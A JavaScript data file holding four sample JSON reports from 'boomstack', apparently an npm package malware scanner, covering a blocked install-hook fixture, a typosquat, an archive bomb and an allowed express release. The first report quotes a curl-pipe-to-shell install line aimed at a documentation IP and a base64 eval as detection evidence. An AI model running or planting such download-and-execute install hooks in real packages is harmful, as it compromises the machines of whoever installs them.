// Example boomstack.report/v1 reports, shown on the home page and in the report viewer.
// Each one is unedited output of `boomstack scan ... --json-out` (boomstack 0.2.0, the code on main).
// To refresh one, rerun its scan and paste the file over the matching "report".
// Kept as a script, not .json files, so the pages also work when opened straight from disk.
// Everything in a report that comes from a package is untrusted: it is only ever rendered as text.
window.BOOMSTACK_SAMPLES = [
 {
  "id": "blocked",
  "title": "Install script runs a download",
  "note": "Example scan of bs-fixture-install-remote, a harmless test package whose install script pipes a download to a shell.",
  "report": {
   "schema": "boomstack.report/v1",
   "generated_at": "2026-12-09T15:47:45.107Z",
   "tool": {
    "name": "boomstack",
    "version": "0.2.0"
   },
   "command": "scan",
   "mode": "developer",
   "target": {
    "kind": "local",
    "spec": null,
    "path": "./fixtures/bs-fixture-install-remote-1.0.0.tgz"
   },
   "package": {
    "ecosystem": "npm",
    "name": "bs-fixture-install-remote",
    "version": "1.0.0",
    "registry": null,
    "tarball_url": null,
    "integrity": "sha512-bCck+hM6vUvjN+jop1SFXBFtP0lB7sPkB+WGByiN+3qtzf62Tso0sR9GWdDEVLAEGp0d1ojzJxrr00w6HAgygA==",
    "integrity_source": "computed",
    "integrity_verified": false,
    "sha256": "57f55dd0e92b1a14770806e52f39354c0c3161123eee58914ed1915b276cf6f4",
    "size_bytes": 367,
    "file_count": 2
   },
   "stages": [
    {
     "id": "interception",
     "label": "Interception",
     "status": "ok",
     "duration_ms": 0,
     "detail": "scan ./fixtures/bs-fixture-install-remote-1.0.0.tgz"
    },
    {
     "id": "resolution",
     "label": "Resolution",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "local file: nothing to resolve"
    },
    {
     "id": "acquisition",
     "label": "Acquisition",
     "status": "ok",
     "duration_ms": 0,
     "detail": "local file, 367 bytes; 2 files read in memory, nothing written to disk"
    },
    {
     "id": "integrity",
     "label": "Integrity",
     "status": "warn",
     "duration_ms": 0,
     "detail": "computed sha512; not checked against a registry"
    },
    {
     "id": "features",
     "label": "Features",
     "status": "ok",
     "duration_ms": 0,
     "detail": "1 JavaScript file analysed, 28 features"
    },
    {
     "id": "plugins",
     "label": "Plugins",
     "status": "ok",
     "duration_ms": 0,
     "detail": "3 ran, 1 skipped, 0 failed; 7 findings"
    },
    {
     "id": "rules",
     "label": "Rule engine",
     "status": "ok",
     "duration_ms": 0,
     "detail": "3 fired: install_hook_remote_exec, install_hook_runs_obfuscated_js, encoded_eval_same_file"
    },
    {
     "id": "ml",
     "label": "ML model",
     "status": "disabled",
     "duration_ms": 0,
     "detail": "no trained model in this build"
    },
    {
     "id": "risk",
     "label": "Risk scoring",
     "status": "ok",
     "duration_ms": 0,
     "detail": "score 1.00, band critical"
    },
    {
     "id": "policy",
     "label": "Policy",
     "status": "ok",
     "duration_ms": 0,
     "detail": "block by rule block-critical"
    },
    {
     "id": "install",
     "label": "Install gate",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "scan does not install"
    },
    {
     "id": "audit",
     "label": "Audit log",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "audit logging is not built yet"
    }
   ],
   "features": {
    "schema": "npm-features-v1",
    "extractor_version": "0.1.0",
    "values": {
     "hasInstallScript": true,
     "useFileSystem": false,
     "useFileSystemInScript": false,
     "containSuspicousString": false,
     "includeIP": true,
     "includeDomain": 3,
     "includeDomainInScript": 3,
     "useNetwork": false,
     "useNetworkInScript": true,
     "useProcess": false,
     "useProcessInScript": false,
     "useProcessEnv": false,
     "useProcessEnvInScript": false,
     "useOperatingSystem": false,
     "useEval": true,
     "includeObfuscatedCode": false,
     "includeBase64String": true,
     "includeBase64StringInScript": true,
     "includeByteString": false,
     "useBase64Conversion": true,
     "useBase64ConversionInScript": true,
     "useBuffer": true,
     "useEncryptAndEncode": false,
     "hasImplicitInstallScript": false,
     "scriptRemoteExec": true,
     "scriptInlineNode": false,
     "scriptReadsSecrets": false,
     "useDynamicFunction": false
    }
   },
   "plugins": [
    {
     "id": "install-hooks",
     "version": "0.1.0",
     "mandatory": true,
     "status": "finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "code-behaviour",
     "version": "0.1.0",
     "mandatory": true,
     "status": "finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "typosquat",
     "version": "0.1.0",
     "mandatory": false,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "metadata-anomaly",
     "version": "0.1.0",
     "mandatory": false,
     "status": "skipped",
     "duration_ms": 0,
     "error": null
    }
   ],
   "findings": [
    {
     "id": "f1",
     "plugin_id": "install-hooks",
     "plugin_version": "0.1.0",
     "signal_id": "hooks.remote_exec",
     "family": "hooks",
     "group": "hooks",
     "severity": "critical",
     "confidence": 0.9,
     "weight": 0.85,
     "contribution": 0.765,
     "in_script": true,
     "counted": true,
     "suppressed_by": null,
     "explanation": "An install script downloads code and runs it straight away.",
     "evidence": [
      {
       "kind": "manifest_field",
       "location": "package/package.json:6",
       "excerpt": "curl -s http://192.0.2.1/x.sh | sh"
      }
     ]
    },
    {
     "id": "f2",
     "plugin_id": "code-behaviour",
     "plugin_version": "0.1.0",
     "signal_id": "code.dynamic_eval",
     "family": "code",
     "group": "code",
     "severity": "high",
     "confidence": 1.0,
     "weight": 0.55,
     "contribution": 0.55,
     "in_script": true,
     "counted": true,
     "suppressed_by": null,
     "explanation": "The code runs strings as code (eval, new Function or vm). It runs at install time.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/install.js:2",
       "excerpt": "eval(Buffer.from(payload, 'base64').toString());"
      }
     ]
    },
    {
     "id": "f3",
     "plugin_id": "code-behaviour",
     "plugin_version": "0.1.0",
     "signal_id": "obf.base64_payload",
     "family": "obf",
     "group": "obf",
     "severity": "high",
     "confidence": 1.0,
     "weight": 0.55,
     "contribution": 0.55,
     "in_script": true,
     "counted": true,
     "suppressed_by": null,
     "explanation": "The code carries a base64-encoded block of text or code. It runs at install time.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/install.js:1",
       "excerpt": "const payload = 'Y29uc29sZS5sb2coImJvb21zdGFjayBmaXh0dXJlOiBoYXJtbGVzcyIp';"
      }
     ]
    },
    {
     "id": "f4",
     "plugin_id": "install-hooks",
     "plugin_version": "0.1.0",
     "signal_id": "hooks.network_fetch",
     "family": "hooks",
     "group": "hooks",
     "severity": "high",
     "confidence": 0.9,
     "weight": 0.55,
     "contribution": 0.495,
     "in_script": true,
     "counted": false,
     "suppressed_by": null,
     "explanation": "An install script uses a download tool.",
     "evidence": [
      {
       "kind": "manifest_field",
       "location": "package/package.json:6",
       "excerpt": "curl -s http://192.0.2.1/x.sh | sh"
      }
     ]
    },
    {
     "id": "f5",
     "plugin_id": "install-hooks",
     "plugin_version": "0.1.0",
     "signal_id": "hooks.runs_js",
     "family": "hooks",
     "group": "hooks",
     "severity": "medium",
     "confidence": 1.0,
     "weight": 0.3,
     "contribution": 0.3,
     "in_script": true,
     "counted": false,
     "suppressed_by": null,
     "explanation": "An install script runs a JavaScript file from the package.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/install.js",
       "excerpt": "preinstall: node install.js"
      }
     ]
    },
    {
     "id": "f6",
     "plugin_id": "install-hooks",
     "plugin_version": "0.1.0",
     "signal_id": "hooks.ip_literal",
     "family": "hooks",
     "group": "hooks",
     "severity": "medium",
     "confidence": 0.9,
     "weight": 0.3,
     "contribution": 0.27,
     "in_script": true,
     "counted": false,
     "suppressed_by": null,
     "explanation": "An install script contains a public IP address.",
     "evidence": [
      {
       "kind": "manifest_field",
       "location": "package/package.json:6",
       "excerpt": "curl -s http://192.0.2.1/x.sh | sh"
      }
     ]
    },
    {
     "id": "f7",
     "plugin_id": "install-hooks",
     "plugin_version": "0.1.0",
     "signal_id": "hooks.present",
     "family": "hooks",
     "group": "hooks",
     "severity": "low",
     "confidence": 1.0,
     "weight": 0.1,
     "contribution": 0.1,
     "in_script": true,
     "counted": false,
     "suppressed_by": null,
     "explanation": "The package runs a script when it is installed.",
     "evidence": [
      {
       "kind": "manifest_field",
       "location": "package/package.json:5",
       "excerpt": "node install.js"
      },
      {
       "kind": "manifest_field",
       "location": "package/package.json:6",
       "excerpt": "curl -s http://192.0.2.1/x.sh | sh"
      }
     ]
    }
   ],
   "risk": {
    "score": 1.0,
    "band": "critical",
    "complete": true,
    "incomplete_reasons": [],
    "components": {
     "s_rule": 1.0,
     "s_plugin": 0.952412,
     "s_ml": null
    },
    "aggregation": "max(s_rule, s_plugin)",
    "ml": {
     "enabled": false,
     "reason": "no trained model in this build"
    },
    "family_scores": {
     "code": 0.55,
     "hooks": 0.765,
     "obf": 0.55
    },
    "rules_fired": [
     {
      "id": "install_hook_remote_exec",
      "score": 1.0,
      "description": "an install script downloads code and runs it"
     },
     {
      "id": "install_hook_runs_obfuscated_js",
      "score": 0.8,
      "description": "install-time JavaScript is obfuscated or runs strings as code: package/install.js"
     },
     {
      "id": "encoded_eval_same_file",
      "score": 0.6,
      "description": "a file carries a base64 payload and runs strings as code: package/install.js"
     }
    ],
    "thresholds": {
     "medium": 0.2,
     "t1": 0.4,
     "t2": 0.75,
     "calibrated": false
    },
    "reasons": [
     "rule install_hook_remote_exec: an install script downloads code and runs it",
     "rule install_hook_runs_obfuscated_js: install-time JavaScript is obfuscated or runs strings as code: package/install.js",
     "rule encoded_eval_same_file: a file carries a base64 payload and runs strings as code: package/install.js",
     "hooks.remote_exec (critical) at package/package.json:6",
     "code.dynamic_eval (high) at package/install.js:2",
     "obf.base64_payload (high) at package/install.js:1"
    ]
   },
   "decision": {
    "action": "block",
    "rule_id": "block-critical",
    "policy_version": "default-0.1",
    "policy_source": "builtin",
    "policy_sha256": "c88cbd8d470fcb54fc4d3cefda3fc8dddbb4eafe0ebd7694b3554ee9a53d894f",
    "exception_id": null,
    "confirmed_by_user": null,
    "effective_action": "block"
   },
   "install": null,
   "limitations": [
    "The risk weights and the t1 and t2 thresholds are placeholders that have not been calibrated on labelled data.",
    "No machine-learning model is used in this version: the score comes from rules and plugins only.",
    "Only this package was checked; its dependencies were not scanned.",
    "Nothing was installed: scan only downloads and reads the package.",
    "The package was read from a local file, so its name and version are what its own package.json claims; nothing checked them against a registry.",
    "The metadata-anomaly plugin was skipped: no registry history for a local tarball.",
    "No audit event was written: audit logging is not built yet."
   ],
   "exit_code": 4,
   "duration_ms": 1
  }
 },
 {
  "id": "typosquat",
  "title": "Name one edit from express",
  "note": "Example scan of expresz, a harmless test package whose name is one edit away from express.",
  "report": {
   "schema": "boomstack.report/v1",
   "generated_at": "2026-12-09T15:47:45.284Z",
   "tool": {
    "name": "boomstack",
    "version": "0.2.0"
   },
   "command": "scan",
   "mode": "developer",
   "target": {
    "kind": "local",
    "spec": null,
    "path": "./fixtures/expresz-1.0.0.tgz"
   },
   "package": {
    "ecosystem": "npm",
    "name": "expresz",
    "version": "1.0.0",
    "registry": null,
    "tarball_url": null,
    "integrity": "sha512-AWAHuRLsMrB5qm2gd6TfpgNdj2vdMQvMu1N8ixSaQn1VpbmfsKr92YiiOTglatFQJLNutv08FzZyvLlC2hz3uQ==",
    "integrity_source": "computed",
    "integrity_verified": false,
    "sha256": "ef4841bd2a3e4f79f901da64c63c421ef622b0c0a7b74e8fd13a6295f79c12fa",
    "size_bytes": 236,
    "file_count": 2
   },
   "stages": [
    {
     "id": "interception",
     "label": "Interception",
     "status": "ok",
     "duration_ms": 0,
     "detail": "scan ./fixtures/expresz-1.0.0.tgz"
    },
    {
     "id": "resolution",
     "label": "Resolution",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "local file: nothing to resolve"
    },
    {
     "id": "acquisition",
     "label": "Acquisition",
     "status": "ok",
     "duration_ms": 0,
     "detail": "local file, 236 bytes; 2 files read in memory, nothing written to disk"
    },
    {
     "id": "integrity",
     "label": "Integrity",
     "status": "warn",
     "duration_ms": 0,
     "detail": "computed sha512; not checked against a registry"
    },
    {
     "id": "features",
     "label": "Features",
     "status": "ok",
     "duration_ms": 0,
     "detail": "1 JavaScript file analysed, 28 features"
    },
    {
     "id": "plugins",
     "label": "Plugins",
     "status": "ok",
     "duration_ms": 0,
     "detail": "3 ran, 1 skipped, 0 failed; 1 findings"
    },
    {
     "id": "rules",
     "label": "Rule engine",
     "status": "ok",
     "duration_ms": 0,
     "detail": "none fired"
    },
    {
     "id": "ml",
     "label": "ML model",
     "status": "disabled",
     "duration_ms": 0,
     "detail": "no trained model in this build"
    },
    {
     "id": "risk",
     "label": "Risk scoring",
     "status": "ok",
     "duration_ms": 0,
     "detail": "score 0.50, band high"
    },
    {
     "id": "policy",
     "label": "Policy",
     "status": "ok",
     "duration_ms": 0,
     "detail": "warn by rule warn-high"
    },
    {
     "id": "install",
     "label": "Install gate",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "scan does not install"
    },
    {
     "id": "audit",
     "label": "Audit log",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "audit logging is not built yet"
    }
   ],
   "features": {
    "schema": "npm-features-v1",
    "extractor_version": "0.1.0",
    "values": {
     "hasInstallScript": false,
     "useFileSystem": false,
     "useFileSystemInScript": false,
     "containSuspicousString": false,
     "includeIP": false,
     "includeDomain": 0,
     "includeDomainInScript": 0,
     "useNetwork": false,
     "useNetworkInScript": false,
     "useProcess": false,
     "useProcessInScript": false,
     "useProcessEnv": false,
     "useProcessEnvInScript": false,
     "useOperatingSystem": false,
     "useEval": false,
     "includeObfuscatedCode": false,
     "includeBase64String": false,
     "includeBase64StringInScript": false,
     "includeByteString": false,
     "useBase64Conversion": false,
     "useBase64ConversionInScript": false,
     "useBuffer": false,
     "useEncryptAndEncode": false,
     "hasImplicitInstallScript": false,
     "scriptRemoteExec": false,
     "scriptInlineNode": false,
     "scriptReadsSecrets": false,
     "useDynamicFunction": false
    }
   },
   "plugins": [
    {
     "id": "install-hooks",
     "version": "0.1.0",
     "mandatory": true,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "code-behaviour",
     "version": "0.1.0",
     "mandatory": true,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "typosquat",
     "version": "0.1.0",
     "mandatory": false,
     "status": "finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "metadata-anomaly",
     "version": "0.1.0",
     "mandatory": false,
     "status": "skipped",
     "duration_ms": 0,
     "error": null
    }
   ],
   "findings": [
    {
     "id": "f1",
     "plugin_id": "typosquat",
     "plugin_version": "0.1.0",
     "signal_id": "name.edit_distance",
     "family": "name",
     "group": "name",
     "severity": "high",
     "confidence": 0.9,
     "weight": 0.55,
     "contribution": 0.495,
     "in_script": false,
     "counted": true,
     "suppressed_by": null,
     "explanation": "The name is one edit away from the popular package 'express'.",
     "evidence": [
      {
       "kind": "metadata",
       "location": "name",
       "excerpt": "expresz vs express (distance 1)"
      }
     ]
    }
   ],
   "risk": {
    "score": 0.495,
    "band": "high",
    "complete": true,
    "incomplete_reasons": [],
    "components": {
     "s_rule": 0.0,
     "s_plugin": 0.495,
     "s_ml": null
    },
    "aggregation": "max(s_rule, s_plugin)",
    "ml": {
     "enabled": false,
     "reason": "no trained model in this build"
    },
    "family_scores": {
     "name": 0.495
    },
    "rules_fired": [],
    "thresholds": {
     "medium": 0.2,
     "t1": 0.4,
     "t2": 0.75,
     "calibrated": false
    },
    "reasons": [
     "name.edit_distance (high) at name"
    ]
   },
   "decision": {
    "action": "warn",
    "rule_id": "warn-high",
    "policy_version": "default-0.1",
    "policy_source": "builtin",
    "policy_sha256": "c88cbd8d470fcb54fc4d3cefda3fc8dddbb4eafe0ebd7694b3554ee9a53d894f",
    "exception_id": null,
    "confirmed_by_user": null,
    "effective_action": "block"
   },
   "install": null,
   "limitations": [
    "The risk weights and the t1 and t2 thresholds are placeholders that have not been calibrated on labelled data.",
    "No machine-learning model is used in this version: the score comes from rules and plugins only.",
    "Only this package was checked; its dependencies were not scanned.",
    "Nothing was installed: scan only downloads and reads the package.",
    "The package was read from a local file, so its name and version are what its own package.json claims; nothing checked them against a registry.",
    "The metadata-anomaly plugin was skipped: no registry history for a local tarball.",
    "No audit event was written: audit logging is not built yet."
   ],
   "exit_code": 3,
   "duration_ms": 1
  }
 },
 {
  "id": "unknown",
  "title": "Scan that could not finish",
  "note": "Example scan of bs-fixture-bomb, a harmless test archive that claims to unpack to far more than it holds, so the scan stops early.",
  "report": {
   "schema": "boomstack.report/v1",
   "generated_at": "2026-12-09T15:47:45.482Z",
   "tool": {
    "name": "boomstack",
    "version": "0.2.0"
   },
   "command": "scan",
   "mode": "developer",
   "target": {
    "kind": "local",
    "spec": null,
    "path": "./fixtures/bs-fixture-bomb-1.0.0.tgz"
   },
   "package": {
    "ecosystem": "npm",
    "name": "bs-fixture-bomb",
    "version": "1.0.0",
    "registry": null,
    "tarball_url": null,
    "integrity": "sha512-b20OyufIZ3ZYOcRo/3rq0HpeTiVWEZXoh7yd3tYukekgEScN1gqd3CJZGUzBdtt42CpC10Una7iVAy0E5pJx7w==",
    "integrity_source": "computed",
    "integrity_verified": false,
    "sha256": "55ef3dfdc18bd2f1f248f0e50bd9b397f084d65079b221731099603f9196242e",
    "size_bytes": 196,
    "file_count": 1
   },
   "stages": [
    {
     "id": "interception",
     "label": "Interception",
     "status": "ok",
     "duration_ms": 0,
     "detail": "scan ./fixtures/bs-fixture-bomb-1.0.0.tgz"
    },
    {
     "id": "resolution",
     "label": "Resolution",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "local file: nothing to resolve"
    },
    {
     "id": "acquisition",
     "label": "Acquisition",
     "status": "warn",
     "duration_ms": 0,
     "detail": "local file, 196 bytes; 1 file read in memory, nothing written to disk"
    },
    {
     "id": "integrity",
     "label": "Integrity",
     "status": "warn",
     "duration_ms": 0,
     "detail": "computed sha512; not checked against a registry"
    },
    {
     "id": "features",
     "label": "Features",
     "status": "ok",
     "duration_ms": 0,
     "detail": "0 JavaScript files analysed, 28 features"
    },
    {
     "id": "plugins",
     "label": "Plugins",
     "status": "ok",
     "duration_ms": 0,
     "detail": "3 ran, 1 skipped, 0 failed; 0 findings"
    },
    {
     "id": "rules",
     "label": "Rule engine",
     "status": "ok",
     "duration_ms": 0,
     "detail": "none fired"
    },
    {
     "id": "ml",
     "label": "ML model",
     "status": "disabled",
     "duration_ms": 0,
     "detail": "no trained model in this build"
    },
    {
     "id": "risk",
     "label": "Risk scoring",
     "status": "warn",
     "duration_ms": 0,
     "detail": "score 0.55, band unknown, scan incomplete"
    },
    {
     "id": "policy",
     "label": "Policy",
     "status": "ok",
     "duration_ms": 0,
     "detail": "warn by rule incomplete-scan"
    },
    {
     "id": "install",
     "label": "Install gate",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "scan does not install"
    },
    {
     "id": "audit",
     "label": "Audit log",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "audit logging is not built yet"
    }
   ],
   "features": {
    "schema": "npm-features-v1",
    "extractor_version": "0.1.0",
    "values": {
     "hasInstallScript": false,
     "useFileSystem": false,
     "useFileSystemInScript": false,
     "containSuspicousString": false,
     "includeIP": false,
     "includeDomain": 0,
     "includeDomainInScript": 0,
     "useNetwork": false,
     "useNetworkInScript": false,
     "useProcess": false,
     "useProcessInScript": false,
     "useProcessEnv": false,
     "useProcessEnvInScript": false,
     "useOperatingSystem": false,
     "useEval": false,
     "includeObfuscatedCode": false,
     "includeBase64String": false,
     "includeBase64StringInScript": false,
     "includeByteString": false,
     "useBase64Conversion": false,
     "useBase64ConversionInScript": false,
     "useBuffer": false,
     "useEncryptAndEncode": false,
     "hasImplicitInstallScript": false,
     "scriptRemoteExec": false,
     "scriptInlineNode": false,
     "scriptReadsSecrets": false,
     "useDynamicFunction": false
    }
   },
   "plugins": [
    {
     "id": "install-hooks",
     "version": "0.1.0",
     "mandatory": true,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "code-behaviour",
     "version": "0.1.0",
     "mandatory": true,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "typosquat",
     "version": "0.1.0",
     "mandatory": false,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "metadata-anomaly",
     "version": "0.1.0",
     "mandatory": false,
     "status": "skipped",
     "duration_ms": 0,
     "error": null
    }
   ],
   "findings": [
    {
     "id": "f1",
     "plugin_id": "acquisition",
     "plugin_version": "0.1.0",
     "signal_id": "archive.limit_exceeded",
     "family": "archive",
     "group": "archive",
     "severity": "high",
     "confidence": 1.0,
     "weight": 0.55,
     "contribution": 0.55,
     "in_script": false,
     "counted": true,
     "suppressed_by": null,
     "explanation": "Reading stopped: declared size over 200 MB.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/huge.bin",
       "excerpt": ""
      }
     ]
    }
   ],
   "risk": {
    "score": 0.55,
    "band": "unknown",
    "complete": false,
    "incomplete_reasons": [
     "reading the archive stopped at a safety limit"
    ],
    "components": {
     "s_rule": 0.0,
     "s_plugin": 0.55,
     "s_ml": null
    },
    "aggregation": "max(s_rule, s_plugin)",
    "ml": {
     "enabled": false,
     "reason": "no trained model in this build"
    },
    "family_scores": {
     "archive": 0.55
    },
    "rules_fired": [],
    "thresholds": {
     "medium": 0.2,
     "t1": 0.4,
     "t2": 0.75,
     "calibrated": false
    },
    "reasons": [
     "archive.limit_exceeded (high) at package/huge.bin",
     "the scan is incomplete: some checks did not finish"
    ]
   },
   "decision": {
    "action": "warn",
    "rule_id": "incomplete-scan",
    "policy_version": "default-0.1",
    "policy_source": "builtin",
    "policy_sha256": "c88cbd8d470fcb54fc4d3cefda3fc8dddbb4eafe0ebd7694b3554ee9a53d894f",
    "exception_id": null,
    "confirmed_by_user": null,
    "effective_action": "block"
   },
   "install": null,
   "limitations": [
    "The risk weights and the t1 and t2 thresholds are placeholders that have not been calibrated on labelled data.",
    "No machine-learning model is used in this version: the score comes from rules and plugins only.",
    "Only this package was checked; its dependencies were not scanned.",
    "Nothing was installed: scan only downloads and reads the package.",
    "The package was read from a local file, so its name and version are what its own package.json claims; nothing checked them against a registry.",
    "The metadata-anomaly plugin was skipped: no registry history for a local tarball.",
    "No audit event was written: audit logging is not built yet."
   ],
   "exit_code": 3,
   "duration_ms": 1
  }
 },
 {
  "id": "allowed",
  "title": "express 5.2.1, allowed",
  "note": "Example scan of express 5.2.1, downloaded from the npm registry.",
  "report": {
   "schema": "boomstack.report/v1",
   "generated_at": "2026-12-09T15:47:45.783Z",
   "tool": {
    "name": "boomstack",
    "version": "0.2.0"
   },
   "command": "scan",
   "mode": "developer",
   "target": {
    "kind": "registry",
    "spec": "express@5.2.1",
    "path": null
   },
   "package": {
    "ecosystem": "npm",
    "name": "express",
    "version": "5.2.1",
    "registry": "https://registry.npmjs.org",
    "tarball_url": "https://registry.npmjs.org/express/-/express-5.2.1.tgz",
    "integrity": "sha512-hIS4idWWai69NezIdRt2xFVofaF4j+6INOpJlVOLDO8zXGpUVEVzIYk12UUi2JzjEzWL3IOAxcTubgz9Po0yXw==",
    "integrity_source": "registry",
    "integrity_verified": true,
    "sha256": "1773a16c02b4422653479b9c4d211268f7022bdac0d817b5698535bb485dd005",
    "size_bytes": 22560,
    "file_count": 10
   },
   "stages": [
    {
     "id": "interception",
     "label": "Interception",
     "status": "ok",
     "duration_ms": 0,
     "detail": "scan express@5.2.1"
    },
    {
     "id": "resolution",
     "label": "Resolution",
     "status": "ok",
     "duration_ms": 96,
     "detail": "express@5.2.1 -> 5.2.1"
    },
    {
     "id": "acquisition",
     "label": "Acquisition",
     "status": "ok",
     "duration_ms": 20,
     "detail": "22560 bytes downloaded; 10 files read in memory, nothing written to disk"
    },
    {
     "id": "integrity",
     "label": "Integrity",
     "status": "ok",
     "duration_ms": 0,
     "detail": "sha512: verified"
    },
    {
     "id": "features",
     "label": "Features",
     "status": "ok",
     "duration_ms": 16,
     "detail": "7 JavaScript files analysed, 28 features"
    },
    {
     "id": "plugins",
     "label": "Plugins",
     "status": "ok",
     "duration_ms": 0,
     "detail": "4 ran, 0 skipped, 0 failed; 3 findings"
    },
    {
     "id": "rules",
     "label": "Rule engine",
     "status": "ok",
     "duration_ms": 0,
     "detail": "none fired"
    },
    {
     "id": "ml",
     "label": "ML model",
     "status": "disabled",
     "duration_ms": 0,
     "detail": "no trained model in this build"
    },
    {
     "id": "risk",
     "label": "Risk scoring",
     "status": "ok",
     "duration_ms": 0,
     "detail": "score 0.10, band low"
    },
    {
     "id": "policy",
     "label": "Policy",
     "status": "ok",
     "duration_ms": 0,
     "detail": "allow by rule default"
    },
    {
     "id": "install",
     "label": "Install gate",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "scan does not install"
    },
    {
     "id": "audit",
     "label": "Audit log",
     "status": "skipped",
     "duration_ms": 0,
     "detail": "audit logging is not built yet"
    }
   ],
   "features": {
    "schema": "npm-features-v1",
    "extractor_version": "0.1.0",
    "values": {
     "hasInstallScript": false,
     "useFileSystem": true,
     "useFileSystemInScript": false,
     "containSuspicousString": false,
     "includeIP": false,
     "includeDomain": 0,
     "includeDomainInScript": 0,
     "useNetwork": true,
     "useNetworkInScript": false,
     "useProcess": false,
     "useProcessInScript": false,
     "useProcessEnv": true,
     "useProcessEnvInScript": false,
     "useOperatingSystem": false,
     "useEval": false,
     "includeObfuscatedCode": false,
     "includeBase64String": false,
     "includeBase64StringInScript": false,
     "includeByteString": false,
     "useBase64Conversion": false,
     "useBase64ConversionInScript": false,
     "useBuffer": true,
     "useEncryptAndEncode": false,
     "hasImplicitInstallScript": false,
     "scriptRemoteExec": false,
     "scriptInlineNode": false,
     "scriptReadsSecrets": false,
     "useDynamicFunction": false
    }
   },
   "plugins": [
    {
     "id": "install-hooks",
     "version": "0.1.0",
     "mandatory": true,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "code-behaviour",
     "version": "0.1.0",
     "mandatory": true,
     "status": "finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "typosquat",
     "version": "0.1.0",
     "mandatory": false,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    },
    {
     "id": "metadata-anomaly",
     "version": "0.1.0",
     "mandatory": false,
     "status": "no_finding",
     "duration_ms": 0,
     "error": null
    }
   ],
   "findings": [
    {
     "id": "f1",
     "plugin_id": "code-behaviour",
     "plugin_version": "0.1.0",
     "signal_id": "net.outbound",
     "family": "net",
     "group": "capability",
     "severity": "low",
     "confidence": 1.0,
     "weight": 0.1,
     "contribution": 0.1,
     "in_script": false,
     "counted": true,
     "suppressed_by": null,
     "explanation": "The code loads a network module.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/lib/application.js:19",
       "excerpt": "var http = require('node:http');"
      },
      {
       "kind": "file",
       "location": "package/lib/request.js:17",
       "excerpt": "var isIP = require('node:net').isIP;"
      },
      {
       "kind": "file",
       "location": "package/lib/request.js:19",
       "excerpt": "var http = require('node:http');"
      },
      {
       "kind": "file",
       "location": "package/lib/response.js:20",
       "excerpt": "var http = require('node:http');"
      },
      {
       "kind": "file",
       "location": "package/lib/utils.js:15",
       "excerpt": "var { METHODS } = require('node:http');"
      }
     ]
    },
    {
     "id": "f2",
     "plugin_id": "code-behaviour",
     "plugin_version": "0.1.0",
     "signal_id": "env.read",
     "family": "env",
     "group": "capability",
     "severity": "info",
     "confidence": 1.0,
     "weight": 0.0,
     "contribution": 0.0,
     "in_script": false,
     "counted": false,
     "suppressed_by": null,
     "explanation": "The code reads environment variables.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/lib/application.js:91",
       "excerpt": "var env = process.env.NODE_ENV || 'development';"
      }
     ]
    },
    {
     "id": "f3",
     "plugin_id": "code-behaviour",
     "plugin_version": "0.1.0",
     "signal_id": "fs.access",
     "family": "fs",
     "group": "capability",
     "severity": "info",
     "confidence": 1.0,
     "weight": 0.0,
     "contribution": 0.0,
     "in_script": false,
     "counted": false,
     "suppressed_by": null,
     "explanation": "The code loads a file-system module.",
     "evidence": [
      {
       "kind": "file",
       "location": "package/lib/application.js:24",
       "excerpt": "var resolve = require('node:path').resolve;"
      },
      {
       "kind": "file",
       "location": "package/lib/response.js:23",
       "excerpt": "var path = require('node:path');"
      },
      {
       "kind": "file",
       "location": "package/lib/response.js:24",
       "excerpt": "var pathIsAbsolute = require('node:path').isAbsolute;"
      },
      {
       "kind": "file",
       "location": "package/lib/view.js:17",
       "excerpt": "var path = require('node:path');"
      },
      {
       "kind": "file",
       "location": "package/lib/view.js:18",
       "excerpt": "var fs = require('node:fs');"
      }
     ]
    }
   ],
   "risk": {
    "score": 0.1,
    "band": "low",
    "complete": true,
    "incomplete_reasons": [],
    "components": {
     "s_rule": 0.0,
     "s_plugin": 0.1,
     "s_ml": null
    },
    "aggregation": "max(s_rule, s_plugin)",
    "ml": {
     "enabled": false,
     "reason": "no trained model in this build"
    },
    "family_scores": {
     "capability": 0.1
    },
    "rules_fired": [],
    "thresholds": {
     "medium": 0.2,
     "t1": 0.4,
     "t2": 0.75,
     "calibrated": false
    },
    "reasons": [
     "net.outbound (low) at package/lib/application.js:19"
    ]
   },
   "decision": {
    "action": "allow",
    "rule_id": "default",
    "policy_version": "default-0.1",
    "policy_source": "builtin",
    "policy_sha256": "c88cbd8d470fcb54fc4d3cefda3fc8dddbb4eafe0ebd7694b3554ee9a53d894f",
    "exception_id": null,
    "confirmed_by_user": null,
    "effective_action": "allow"
   },
   "install": null,
   "limitations": [
    "The risk weights and the t1 and t2 thresholds are placeholders that have not been calibrated on labelled data.",
    "No machine-learning model is used in this version: the score comes from rules and plugins only.",
    "Only this package was checked; its dependencies were not scanned.",
    "Nothing was installed: scan only downloads and reads the package.",
    "No audit event was written: audit logging is not built yet."
   ],
   "exit_code": 0,
   "duration_ms": 135
  }
 }
];
